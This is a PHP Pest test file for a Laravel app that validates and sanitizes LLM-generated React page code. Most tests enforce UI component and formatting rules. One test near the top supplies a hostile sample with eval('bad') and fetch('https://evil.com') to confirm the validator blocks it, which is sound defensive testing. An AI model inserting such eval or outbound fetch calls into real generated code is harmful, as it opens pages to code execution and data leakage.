<?php

use App\Construtor\Agents\StructuredOutputNormalizer;
use App\Construtor\Codegen\GeneratedCodeSanitizer;
use App\Construtor\Codegen\GeneratedCodeValidator;
use App\Construtor\Codegen\SecurityGate;
use App\Construtor\Schema\PatchApplier;
use App\Enums\ConstrutorRenderMode;
use App\Models\ConstrutorPage;
use App\Services\Construtor\ConstrutorPreviewService;
use App\Services\Construtor\ConstrutorStudioService;
use Laravel\Ai\Exceptions\RateLimitedException;

it('generated code validator blocks eval and fetch', function () {
    $validator = app(GeneratedCodeValidator::class);

    $errors = $validator->validate([
        'pages/x/Page.tsx' => "import { requestApi } from '@/utils/apiV1Client';\neval('bad');\nfetch('https://evil.com');",
    ]);

    expect($errors)->not->toBeEmpty();
});

it('generated code validator rejects homemade table metric and button', function () {
    $validator = app(GeneratedCodeValidator::class);

    $table = <<<'TSX'
import { requestApi } from '@/utils/apiV1Client';
export default function Page() {
  return <table><thead><tr><th>Nome</th></tr></thead></table>;
}
TSX;

    $metricCard = <<<'TSX'
import { requestApi } from '@/utils/apiV1Client';
function MetricCard({ label, value }) {
  return <div>{label}: {value}</div>;
}
export default function Page() {
  return <MetricCard label="Total" value={1} />;
}
TSX;

    $button = <<<'TSX'
import { requestApi } from '@/utils/apiV1Client';
export default function Page() {
  return <button type="button">Salvar</button>;
}
TSX;

    expect($validator->validate(['pages/x/Page.tsx' => $table])[0])->toContain('DataTable');
    expect($validator->validate(['pages/x/Page.tsx' => $metricCard])[0])->toContain('Metric');
    expect($validator->validate(['pages/x/Page.tsx' => $button])[0])->toContain('PrimaryButton');
});

it('generated code validator rejects homemade modal overlay and area chartType', function () {
    $validator = app(GeneratedCodeValidator::class);

    $overlay = <<<'TSX'
import { requestApi } from '@/utils/apiV1Client';
export default function Page() {
  return <div className="fixed inset-0 bg-black bg-opacity-50">Detalhes</div>;
}
TSX;

    $area = <<<'TSX'
import { Chart } from '@/Components/Chart';
export default function Page() {
  return <Chart chartType="area" title="Fluxo" series={[{ label: 'Jan', value: 10 }]} />;
}
TSX;

    expect($validator->validate(['pages/x/Page.tsx' => $overlay])[0])->toContain('CompactFormModal');
    expect($validator->validate(['pages/x/Page.tsx' => $area])[0])->toContain('pie, bar ou line');
});

it('generated code validator rejects CompactFormModal without import', function () {
    $validator = app(GeneratedCodeValidator::class);

    $content = <<<'TSX'
export default function Page() {
  return <CompactFormModal show title="Detalhes" onClose={() => {}}>ok</CompactFormModal>;
}
TSX;

    expect($validator->validate(['pages/x/Page.tsx' => $content])[0])->toContain('Importe CompactFormModal');
});

it('generated code validator rejects DataTable rows passed through data prop', function () {
    $validator = app(GeneratedCodeValidator::class);

    $content = <<<'TSX'
import { DataTable } from '@/Components';

export default function Page({ rows }) {
  return (
    <DataTable
      columns={[{ key: 'number', label: 'Contrato', render: (row) => row.number ?? '—' }]}
      data={rows}
      emptyState={{ title: 'Nada', message: 'Sem dados' }}
    />
  );
}
TSX;

    expect(implode(' ', $validator->validate(['pages/x/Page.tsx' => $content])))->toContain('prop rows');
    expect(implode(' ', $validator->validate(['pages/x/Page.tsx' => str_replace('data={rows}', 'rows={rows}', $content)])))->not->toContain('prop rows');
});

it('generated code validator allows chart components and relative imports', function () {
    $validator = app(GeneratedCodeValidator::class);

    $content = <<<'TSX'
import React from 'react';
import { requestApi } from '@/utils/apiV1Client';
import { Chart } from '@/Components/Chart';
import UfChart from './components/UfChart';

export default function Page() {
  return <Chart chartType="bar" title="UF" series={[]} />;
}
TSX;

    expect($validator->validate(['pages/page-id/Page.tsx' => $content]))->toBeEmpty();
});

it('generated code validator rejects highcharts series on Chart', function () {
    $validator = app(GeneratedCodeValidator::class);

    $content = <<<'TSX'
import { useState, useEffect } from 'react';
import { requestApi } from '@/utils/apiV1Client';
import { Chart } from '@/Components/Chart';
import { Metric } from '@/Components/Metric';

export default function Page() {
  const [total, setTotal] = useState(0);
  useEffect(() => { requestApi({ method: 'GET', path: '/api/v1/financial-titles' }).then((r) => setTotal(r.meta?.total ?? 0)); }, []);
  return (
    <>
      <Metric label="Total" value={total} />
      <Chart chartType="bar" title="A pagar" series={[{ name: 'A Pagar', data: [1, 2, 3] }]} />
    </>
  );
}
TSX;

    $errors = $validator->validate(['pages/page-id/Page.tsx' => $content]);

    expect($errors)->not->toBeEmpty()
        ->and($errors[0])->toContain('label, value');
});

it('generated code validator rejects hardcoded metric when requestApi is used', function () {
    $validator = app(GeneratedCodeValidator::class);

    $content = <<<'TSX'
import { useState } from 'react';
import { requestApi } from '@/utils/apiV1Client';
import { Metric } from '@/Components/Metric';

export default function Page() {
  const [rows, setRows] = useState([]);
  requestApi({ method: 'GET', path: '/api/v1/financial-titles' }).then((r) => setRows(r.data ?? []));
  return <Metric label="Total a Pagar" value={42} />;
}
TSX;

    expect($validator->validate(['pages/page-id/Page.tsx' => $content]))->not->toBeEmpty();
});

it('generated code validator reports blocked import name', function () {
    $validator = app(GeneratedCodeValidator::class);

    $errors = $validator->validate([
        'pages/page-id/Page.tsx' => "import axios from 'axios';\nexport default function Page(){return null;}",
    ]);

    expect($errors[0])->toContain('axios');
});

it('generated code validator accepts escaped slash imports from llm json', function () {
    $validator = app(GeneratedCodeValidator::class);

    $content = <<<'TSX'
import { requestApi } from '@\/utils\/apiV1Client';
import { Chart } from '@\/Components\/Chart';
export default function Page() { return null; }
TSX;

    expect($validator->validate(['pages/page-id/Page.tsx' => $content]))->toBeEmpty();
});

it('generated code sanitizer normalizes escaped import paths', function () {
    $sanitizer = app(GeneratedCodeSanitizer::class);

    $content = "import { requestApi } from '@\\/utils\\/apiV1Client';";
    $sanitized = $sanitizer->sanitizeSource($content);

    expect($sanitized)->toBe("import { requestApi } from '@/utils/apiV1Client';");
});

it('structured output normalizer decodes files map format', function () {
    $normalizer = app(StructuredOutputNormalizer::class);

    $result = $normalizer->normalize([
        'mode' => 'patch',
        'impossible' => false,
        'assistantMessage' => 'ok',
        'filesJson' => json_encode([
            'pages/x/Page.tsx' => 'export default function Page(){return null;}',
        ], JSON_THROW_ON_ERROR),
    ]);

    expect($result['files']['pages/x/Page.tsx'] ?? null)->toContain('export default');
});

it('structured output normalizer recovers tsx block from raw text', function () {
    $normalizer = app(StructuredOutputNormalizer::class);
    $content = 'export default function Page(){return <div>Recuperado</div>;}';

    $files = $normalizer->recoverFilesFromText("```tsx\n{$content}\n```", 'page-id');

    expect($files['pages/page-id/Page.tsx'] ?? null)->toBe($content);
});

it('security gate rejects router.post mutations', function () {
    $gate = app(SecurityGate::class);

    $result = $gate->validate([
        'pages/x/Page.tsx' => "import { router } from '@inertiajs/react';\nrouter.post('/partners');",
    ]);

    expect($result['valid'])->toBeFalse();
});

it('generated code sanitizer normalizes ConfirmDialog default import', function () {
    $sanitizer = app(GeneratedCodeSanitizer::class);

    $content = "import ConfirmDialog from '@/Components/ConfirmDialog';\nexport default function Page(){return null;}";
    $sanitized = $sanitizer->sanitizeSource($content);

    expect($sanitized)->toContain("import { useConfirm } from '@/Components/ConfirmDialog';")
        ->not->toContain('import ConfirmDialog from');
});

it('generated code sanitizer replaces unsafe amount toFixed with formatMoney', function () {
    $sanitizer = app(GeneratedCodeSanitizer::class);

    $content = <<<'TSX'
export default function Page() {
  return <div>Valor: R$ {card.amount.toFixed(2)}</div>;
}
TSX;

    $sanitized = $sanitizer->sanitizeSource($content);

    expect($sanitized)->toContain('{formatMoney(card.amount)}')
        ->toContain("import { formatMoney } from '@/utils/money';")
        ->not->toContain('toFixed');
});

it('generated code sanitizer unwraps formatMoney inside Metric value', function () {
    $sanitizer = app(GeneratedCodeSanitizer::class);

    $content = <<<'TSX'
import { Metric } from '@/Components/Metric';
export default function Page() {
  return <Metric label="Total" value={formatMoney(total)} format="currency" />;
}
TSX;

    $sanitized = $sanitizer->sanitizeSource($content);

    expect($sanitized)
        ->toContain('value={total}')
        ->not->toContain('value={formatMoney(total)}');
});

it('generated code sanitizer unwraps formatMoney with nested reduce parentheses', function () {
    $sanitizer = app(GeneratedCodeSanitizer::class);

    $content = <<<'TSX'
import { Metric } from '@/Components/Metric';
export default function Page() {
  return <Metric label="Total" value={formatMoney(rows.reduce((total, item) => total + item.amount, 0))} format="currency" />;
}
TSX;

    $sanitized = $sanitizer->sanitizeSource($content);

    expect($sanitized)
        ->toContain('value={rows.reduce((total, item) => total + item.amount, 0)}')
        ->not->toContain('value={formatMoney(');
});

it('generated code sanitizer fixes cash-flow year window and entry_date', function () {
    $sanitizer = app(GeneratedCodeSanitizer::class);

    $content = <<<'TSX'
import { Chart } from '@/Components/Chart';
export default function Page() {
  const res = await requestApi({ method: 'GET', path: '/api/v1/cash-flow', query: { from: '2023-01-01', to: '2023-12-31' } });
  return <Chart title="Fluxo" series={topNWithOthers((res.data ?? []).map((item) => ({ label: item.date, value: item.amount })))} />;
}
TSX;

    $sanitized = $sanitizer->sanitizeSource($content);

    expect($sanitized)
        ->toContain('setMonth')
        ->toContain('entry_date')
        ->not->toContain('2023-01-01')
        ->not->toContain('item.date');
});

it('generated code sanitizer replaces toLocaleDateString with formatDateTime', function () {
    $sanitizer = app(GeneratedCodeSanitizer::class);

    $content = <<<'TSX'
export default function Page() {
  return <span>{new Date(row.date).toLocaleDateString()}</span>;
}
TSX;

    $sanitized = $sanitizer->sanitizeSource($content);

    expect($sanitized)
        ->toContain('{formatDateTime(row.date)}')
        ->toContain("import { formatDateTime } from '@/utils/datetime';")
        ->not->toContain('toLocaleDateString');
});

it('generated code sanitizer protects .map calls against undefined arrays', function () {
    $sanitizer = app(GeneratedCodeSanitizer::class);

    $content = <<<'TSX'
export default function Page() {
  const labels = rows.map((row) => row.name);
  return <div>{labels.join(', ')}</div>;
}
TSX;

    $sanitized = $sanitizer->sanitizeSource($content);

    expect($sanitized)
        ->toContain('(rows ?? []).map(')
        ->not->toContain('rows.map(');
});

it('generated code validator rejects toLocaleDateString and SearchSelect value/label options', function () {
    $validator = app(GeneratedCodeValidator::class);

    $dates = <<<'TSX'
export default function Page() {
  return <span>{new Date(row.created_at).toLocaleDateString()}</span>;
}
TSX;

    $select = <<<'TSX'
import SearchSelect from '@/Components/Form/SearchSelect';
export default function Page() {
  return <SearchSelect value={id} onChange={setId} options={rows.map(w => ({ label: w.name, value: w.id }))} />;
}
TSX;

    expect($validator->validate(['pages/x/Page.tsx' => $dates])[0])->toContain('formatDateTime');
    expect($validator->validate(['pages/x/Page.tsx' => $select])[0])->toContain('id, name');
});

it('generated code sanitizer converts native input to TextInput', function () {
    $sanitizer = app(GeneratedCodeSanitizer::class);
    $validator = app(GeneratedCodeValidator::class);

    $content = <<<'TSX'
import { useState } from 'react';
export default function Page() {
  const [name, setName] = useState('');
  return <input className="w-full" value={name} onChange={(event) => setName(event.target.value)} />;
}
TSX;

    $sanitized = $sanitizer->sanitizeSource($content);

    expect($sanitized)
        ->toContain('<TextInput')
        ->toContain("import TextInput from '@/Components/TextInput';")
        ->not->toMatch('/<input\b(?![^>]*type=["\']hidden["\'])/');

    expect($validator->validate(['pages/x/Page.tsx' => $sanitized]))->toBeEmpty();
});

it('generated code sanitizer injects CompactFormModal into the kit barrel import', function () {
    $sanitizer = app(GeneratedCodeSanitizer::class);

    $content = <<<'TSX'
import { Chart, DataTable, SecondaryButton, TextInput } from '@/Components';
export default function Page() {
  return <CompactFormModal show title="Detalhes" onClose={() => {}}>ok</CompactFormModal>;
}
TSX;

    $sanitized = $sanitizer->sanitizeSource($content);

    expect($sanitized)->toContain('CompactFormModal')
        ->and($sanitized)->toMatch('/import\s*\{[^}]*\bCompactFormModal\b[^}]*\}\s*from\s*[\'"]@\/Components[\'"]/');
});

it('page primary entrypoint resolves Page.tsx path', function () {
    $page = new ConstrutorPage;
    $page->id = 'uuid-here';

    expect($page->primaryEntrypoint())->toBe('pages/uuid-here/Page.tsx');
});

it('codegen page isCodegen returns true', function () {
    $page = new ConstrutorPage(['render_mode' => ConstrutorRenderMode::Codegen]);

    expect($page->isCodegen())->toBeTrue();
});

it('schema page isCodegen returns false', function () {
    $page = new ConstrutorPage(['render_mode' => ConstrutorRenderMode::Schema]);

    expect($page->isCodegen())->toBeFalse();
});

it('patch applier throws on unknown operation', function () {
    expect(fn () => PatchApplier::apply(['layout' => ['components' => []]], [
        'operations' => [['action' => 'unknown-op']],
    ]))->toThrow(InvalidArgumentException::class);
});

it('preview bundle compiles CompactFormModal with Chart headerActions', function () {
    $content = <<<'TSX'
import { useState } from 'react';
import { Chart } from '@/Components/Chart';
import CompactFormModal from '@/Components/CompactFormModal';
import DataTable from '@/Components/DataTable';
import SecondaryButton from '@/Components/SecondaryButton';

export default function Page() {
  const [details, setDetails] = useState(null);
  const rows = [{ id: '1', description: 'Título', amount: 10 }];

  return (
    <>
      <Chart
        chartType="bar"
        title="Por situação"
        format="currency"
        series={[{ label: 'Em aberto', value: 10 }]}
        headerActions={<SecondaryButton type="button" onClick={() => setDetails(rows)}>Ver detalhes</SecondaryButton>}
      />
      <CompactFormModal show={details != null} title="Detalhes" maxWidth="4xl" zIndex={80} onClose={() => setDetails(null)}>
        <DataTable columns={[{ key: 'description', label: 'Descrição' }]} paginator={{ data: details ?? [] }} emptyState={{ title: 'Vazio', message: 'Sem registros.' }} />
      </CompactFormModal>
    </>
  );
}
TSX;

    $result = app(ConstrutorPreviewService::class)->bundleForPreview([
        'pages/page-id/Page.tsx' => $content,
    ]);

    expect($result['success'])->toBeTrue()
        ->and($result['error'] ?? null)->toBeNull();
});

it('preview bundle compiles CompactFormModal with ModuleTabsShell', function () {
    $content = <<<'TSX'
import { useState } from 'react';
import CompactFormModal from '@/Components/CompactFormModal';
import ModuleTabsShell from '@/Components/ModuleTabsShell';
import TextInput from '@/Components/TextInput';
import InputLabel from '@/Components/InputLabel';

export default function Page() {
  const [tab, setTab] = useState('dados');

  return (
    <CompactFormModal show title="Novo Cliente" maxWidth="4xl" zIndex={80} onClose={() => {}}>
      <ModuleTabsShell
        tabs={[
          { id: 'dados', label: 'Dados pessoais', icon: 'user' },
          { id: 'endereco', label: 'Endereço', icon: 'location-dot' },
        ]}
        activeTab={tab}
        onTabChange={setTab}
      >
        {tab === 'dados' && (
          <div>
            <InputLabel value="Nome" htmlFor="name" />
            <TextInput id="name" />
          </div>
        )}
      </ModuleTabsShell>
    </CompactFormModal>
  );
}
TSX;

    $result = app(ConstrutorPreviewService::class)->bundleForPreview([
        'pages/page-id/Page.tsx' => $content,
    ]);

    expect($result['success'])->toBeTrue()
        ->and($result['error'] ?? null)->toBeNull();
});

it('explains openai rate limits instead of the generic codegen failure', function () {
    $method = new ReflectionMethod(ConstrutorStudioService::class, 'humanizeGenerationFailure');

    expect($method->invoke(app(ConstrutorStudioService::class), RateLimitedException::forProvider('openai')))
        ->toBe('A IA está temporariamente limitada (muitas requisições). Aguarde um minuto e envie o pedido de novo.');
});

it('preview bundle wraps Page with ConfirmProvider so useConfirm works', function () {
    $content = <<<'TSX'
import { useConfirm } from '@/Components/ConfirmDialog';
import DangerButton from '@/Components/DangerButton';

export default function Page() {
  const confirm = useConfirm();

  return (
    <DangerButton type="button" onClick={() => confirm({ title: 'Excluir', message: 'Confirma?' })}>
      Excluir
    </DangerButton>
  );
}
TSX;

    $result = app(ConstrutorPreviewService::class)->bundleForPreview([
        'pages/page-id/Page.tsx' => $content,
    ]);

    expect($result['success'])->toBeTrue()
        ->and($result['error'] ?? null)->toBeNull()
        ->and($result['bundle'])->toContain('ConfirmProvider');
});
